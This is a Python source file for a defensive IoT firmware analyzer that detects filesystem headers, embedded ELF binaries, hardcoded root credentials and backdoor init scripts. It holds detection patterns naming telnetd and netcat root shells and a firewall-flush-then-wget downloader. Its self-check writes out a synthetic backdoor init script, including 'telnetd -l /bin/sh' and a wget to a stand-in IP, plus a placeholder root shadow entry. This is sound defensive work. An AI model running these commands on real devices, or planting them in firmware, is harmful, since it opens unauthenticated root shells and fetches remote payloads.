"""firmware_elf_iot_analyzer.py -- Zero-dependency bounded IoT firmware & embedded ELF analyzer.

Scans embedded firmware images (up to 32 MiB via read-only mmap) for:
  - `fw.fs.squashfs_or_uboot_image` (low): U-Boot uImage, SquashFS, CPIO newc, JFFS2 headers
  - `fw.fs.embedded_elf_binary` (medium): embedded ARM/AArch64/MIPS/RISC-V/x86 ELF headers
  - `fw.fs.hardcoded_shadow_or_cred` (high): hardcoded root shadow entry or passwordless root login
  - `fw.fs.backdoor_init_script` (high): telnetd/netcat root shell or firewall-flush downloader in rcS

Standalone CLI:
    python firmware_elf_iot_analyzer.py <image.bin> [--max-scan-bytes 33554432] [--compact]
    python firmware_elf_iot_analyzer.py --self-check
"""
from __future__ import annotations

import argparse
import json
import mmap
import os
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

SCHEMA_VERSION = "rewb.firmware_deep.v1"
TOOL_NAME = "firmware_elf_iot_analyzer"
DEFAULT_MAX_SCAN_BYTES = 32 * 1024 * 1024
_MAX_HITS_PER_KIND = 16
_MAX_ELFS = 32

_UBOOT_MAGIC = b"\x27\x05\x19\x56"
_SQUASHFS_MAGICS: tuple[tuple[str, bytes], ...] = (
    ("squashfs_le", b"hsqs"),
    ("squashfs_be", b"sqsh"),
)
_CPIO_MAGICS: tuple[tuple[str, bytes], ...] = (
    ("cpio_newc", b"070701"),
    ("cpio_crc", b"070702"),
)
_JFFS2_NODE_MAGICS: tuple[tuple[str, bytes], ...] = (
    ("jffs2_le_dirent", b"\x85\x19\x01\xe0"),
    ("jffs2_le_inode", b"\x85\x19\x02\xe0"),
    ("jffs2_be_dirent", b"\x19\x85\xe0\x01"),
    ("jffs2_be_inode", b"\x19\x85\xe0\x02"),
)

_ELF_MAGIC = b"\x7fELF"
_ELF_MACHINES: dict[int, str] = {
    3: "x86",
    8: "MIPS",
    20: "PowerPC",
    40: "ARM",
    42: "SuperH",
    62: "x86_64",
    183: "AArch64",
    243: "RISC-V",
}

_SHADOW_PATTERNS: tuple[tuple[str, re.Pattern[bytes]], ...] = (
    ("shadow_root_hash", re.compile(rb"root:\$[156y]\$[A-Za-z0-9./$]{8,}")),
    ("shadow_root_empty", re.compile(rb"root::0:0:")),
    ("telnet_autologin_root", re.compile(rb"login\s+-f\s+root\b")),
)

_BACKDOOR_INIT_PATTERNS: tuple[tuple[str, re.Pattern[bytes]], ...] = (
    ("telnetd_root_shell", re.compile(rb"telnetd\s+[^\r\n]{0,32}-l\s+/bin/(?:a?sh|bash)\b")),
    ("netcat_shell_exec", re.compile(rb"(?:busybox\s+)?nc\s+[^\r\n]{0,32}-e\s+/bin/(?:a?sh|bash)\b")),
    ("iptables_flush_wget", re.compile(rb"iptables\s+-F\s*&&\s*(?:wget|curl)\b")),
)


def _find_all_offsets(data: bytes, needle: bytes, limit: int = _MAX_HITS_PER_KIND) -> list[int]:
    offsets: list[int] = []
    pos = 0
    step = len(needle)
    while len(offsets) < limit:
        idx = data.find(needle, pos)
        if idx == -1:
            break
        offsets.append(idx)
        pos = idx + step
    return offsets


def _scan_embedded_elfs(data: bytes, limit: int = _MAX_ELFS) -> list[dict[str, Any]]:
    hits: list[dict[str, Any]] = []
    n = len(data)
    pos = 0
    while len(hits) < limit:
        idx = data.find(_ELF_MAGIC, pos)
        if idx == -1 or idx + 24 > n:
            break
        ei_class = data[idx + 4]
        ei_data = data[idx + 5]
        if ei_class in (1, 2) and ei_data in (1, 2):
            endian = "<" if ei_data == 1 else ">"
            e_type, e_machine = struct.unpack_from(f"{endian}HH", data, idx + 16)
            if e_type in (1, 2, 3, 4) and e_machine in _ELF_MACHINES:
                hits.append({
                    "offset": idx,
                    "bits": 32 if ei_class == 1 else 64,
                    "endian": "LE" if ei_data == 1 else "BE",
                    "arch": _ELF_MACHINES[e_machine],
                })
                pos = idx + 64
                continue
        pos = idx + 4
    return hits


def analyze_firmware_bytes(
    data: bytes,
    *,
    artifact_name: str = "firmware.bin",
    truncated: bool = False,
) -> dict[str, Any]:
    """Analyze bounded firmware image bytes for FS headers, embedded ELFs, creds, and init backdoors."""
    t0 = time.perf_counter()
    clean_name = artifact_name.replace("\\", "/").rsplit("/", 1)[-1] or "firmware.bin"
    findings: list[dict[str, Any]] = []

    # 1. Firmware container & filesystem headers
    fs_headers: list[dict[str, Any]] = []
    for off in _find_all_offsets(data, _UBOOT_MAGIC):
        if off + 64 <= len(data):
            fs_headers.append({"kind": "uboot_uimage", "offset": off})
    for kind, magic in _SQUASHFS_MAGICS:
        for off in _find_all_offsets(data, magic):
            if off + 96 <= len(data):
                fs_headers.append({"kind": kind, "offset": off})
    for kind, magic in _CPIO_MAGICS:
        for off in _find_all_offsets(data, magic):
            if off + 110 <= len(data):
                fs_headers.append({"kind": kind, "offset": off})
    for kind, magic in _JFFS2_NODE_MAGICS:
        for off in _find_all_offsets(data, magic, limit=4):
            fs_headers.append({"kind": kind, "offset": off})

    fs_headers.sort(key=lambda item: (item["offset"], item["kind"]))
    if fs_headers:
        kinds = sorted({h["kind"] for h in fs_headers})
        msg = f"Firmware container/filesystem headers detected: {', '.join(kinds)}"
        findings.append({
            "rule": "fw.fs.squashfs_or_uboot_image",
            "severity": "low",
            "title": msg,
            "message": msg,
            "evidence": {
                "artifact": clean_name,
                "kinds": kinds,
                "headers": fs_headers[:_MAX_HITS_PER_KIND],
            },
            "tool": TOOL_NAME,
        })

    # 2. Embedded ELF headers
    elf_hits = _scan_embedded_elfs(data)
    if elf_hits:
        archs = sorted({e["arch"] for e in elf_hits})
        msg = f"Embedded ELF binaries detected ({len(elf_hits)} headers: {', '.join(archs)})"
        findings.append({
            "rule": "fw.fs.embedded_elf_binary",
            "severity": "medium",
            "title": msg,
            "message": msg,
            "evidence": {
                "artifact": clean_name,
                "count": len(elf_hits),
                "architectures": archs,
                "samples": elf_hits[:8],
            },
            "tool": TOOL_NAME,
        })

    # 3. Hardcoded root shadow / default telnet credentials (never emit raw credential text)
    cred_hits: list[dict[str, Any]] = []
    for kind, pat in _SHADOW_PATTERNS:
        for m in pat.finditer(data):
            cred_hits.append({"kind": kind, "offset": m.start()})
            if len(cred_hits) >= _MAX_HITS_PER_KIND:
                break
    if cred_hits:
        cred_kinds = sorted({c["kind"] for c in cred_hits})
        msg = f"Hardcoded root shadow/login credential indicator in firmware: {', '.join(cred_kinds)}"
        findings.append({
            "rule": "fw.fs.hardcoded_shadow_or_cred",
            "severity": "high",
            "title": msg,
            "message": msg,
            "evidence": {
                "artifact": clean_name,
                "kinds": cred_kinds,
                "hits": cred_hits[:_MAX_HITS_PER_KIND],
            },
            "tool": TOOL_NAME,
        })

    # 4. Backdoor init / rcS scripts
    init_hits: list[dict[str, Any]] = []
    for kind, pat in _BACKDOOR_INIT_PATTERNS:
        for m in pat.finditer(data):
            init_hits.append({"kind": kind, "offset": m.start()})
            if len(init_hits) >= _MAX_HITS_PER_KIND:
                break
    if init_hits:
        init_kinds = sorted({h["kind"] for h in init_hits})
        msg = f"Backdoor init/rcS shell command detected in firmware: {', '.join(init_kinds)}"
        findings.append({
            "rule": "fw.fs.backdoor_init_script",
            "severity": "high",
            "title": msg,
            "message": msg,
            "evidence": {
                "artifact": clean_name,
                "kinds": init_kinds,
                "hits": init_hits[:_MAX_HITS_PER_KIND],
            },
            "tool": TOOL_NAME,
        })

    return {
        "schema": SCHEMA_VERSION,
        "artifact_name": clean_name,
        "bytes_scanned": len(data),
        "truncated": truncated,
        "fs_header_count": len(fs_headers),
        "embedded_elf_count": len(elf_hits),
        "findings": findings,
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
    }


def analyze_firmware_file(
    path: str | Path,
    *,
    max_scan_bytes: int = DEFAULT_MAX_SCAN_BYTES,
) -> dict[str, Any]:
    """Read up to `max_scan_bytes` from a firmware file via read-only mmap and analyze it."""
    p = Path(path)
    if not p.is_file():
        raise FileNotFoundError(f"Firmware image not found: {p.name}")
    file_size = p.stat().st_size
    if file_size <= 0:
        return analyze_firmware_bytes(b"", artifact_name=p.name, truncated=False)

    cap = max(1, min(file_size, max_scan_bytes))
    truncated = file_size > max_scan_bytes
    fd = os.open(p, os.O_RDONLY | getattr(os, "O_BINARY", 0))
    try:
        mm = mmap.mmap(fd, cap, access=mmap.ACCESS_READ)
        try:
            buf = bytes(mm[:cap])
        finally:
            mm.close()
    finally:
        os.close(fd)
    return analyze_firmware_bytes(buf, artifact_name=p.name, truncated=truncated)


def _build_synthetic_arm_elf32() -> bytes:
    e_ident = b"\x7fELF\x01\x01\x01" + b"\x00" * 9
    return e_ident + struct.pack("<HHI", 2, 40, 1) + b"\x00" * 40


def _self_check() -> dict[str, Any]:
    t0 = time.perf_counter()
    # Construct synthetic composite firmware image in memory (0 real secrets)
    uboot_hdr = _UBOOT_MAGIC + b"\x00" * 64
    squash_hdr = b"hsqs" + b"\x00" * 96
    arm_elf = _build_synthetic_arm_elf32()
    shadow_entry = b"root:$6$saltsalt$syntheticplaceholder0000:19000:0:99999:7:::\n"
    init_script = b"#!/bin/sh\ntelnetd -l /bin/sh &\niptables -F && wget http://192.0.2.1/p\n"
    malicious_blob = uboot_hdr + squash_hdr + arm_elf + shadow_entry + init_script
    clean_blob = b"clean-firmware-metadata-block-v1\n" * 16

    res_mal = analyze_firmware_bytes(malicious_blob, artifact_name="router_fw.bin")
    res_clean = analyze_firmware_bytes(clean_blob, artifact_name="clean_rom.bin")

    mal_rules = sorted(f["rule"] for f in res_mal["findings"])
    expected = [
        "fw.fs.backdoor_init_script",
        "fw.fs.embedded_elf_binary",
        "fw.fs.hardcoded_shadow_or_cred",
        "fw.fs.squashfs_or_uboot_image",
    ]
    serialized = json.dumps(res_mal)
    redacted_ok = "syntheticplaceholder0000" not in serialized
    ok = (
        res_mal["schema"] == SCHEMA_VERSION
        and mal_rules == expected
        and len(res_clean["findings"]) == 0
        and redacted_ok
    )
    return {
        "ok": ok,
        "schema": SCHEMA_VERSION,
        "malicious_rules": mal_rules,
        "clean_findings": len(res_clean["findings"]),
        "redacted_ok": redacted_ok,
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Bounded IoT firmware & embedded ELF deep analyzer")
    parser.add_argument("image", nargs="?", help="Path to firmware binary image")
    parser.add_argument(
        "--max-scan-bytes",
        type=int,
        default=DEFAULT_MAX_SCAN_BYTES,
        help="Maximum bytes to scan (default 32 MiB)",
    )
    parser.add_argument("--compact", action="store_true", help="Emit compact JSON")
    parser.add_argument("--self-check", action="store_true", help="Run built-in self-check")
    args = parser.parse_args(argv)

    if args.self_check:
        res = _self_check()
        print(json.dumps(res, indent=None if args.compact else 2))
        return 0 if res["ok"] else 1

    if not args.image:
        parser.error("image path required unless --self-check is specified")

    res = analyze_firmware_file(args.image, max_scan_bytes=args.max_scan_bytes)
    print(json.dumps(res, indent=None if args.compact else 2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
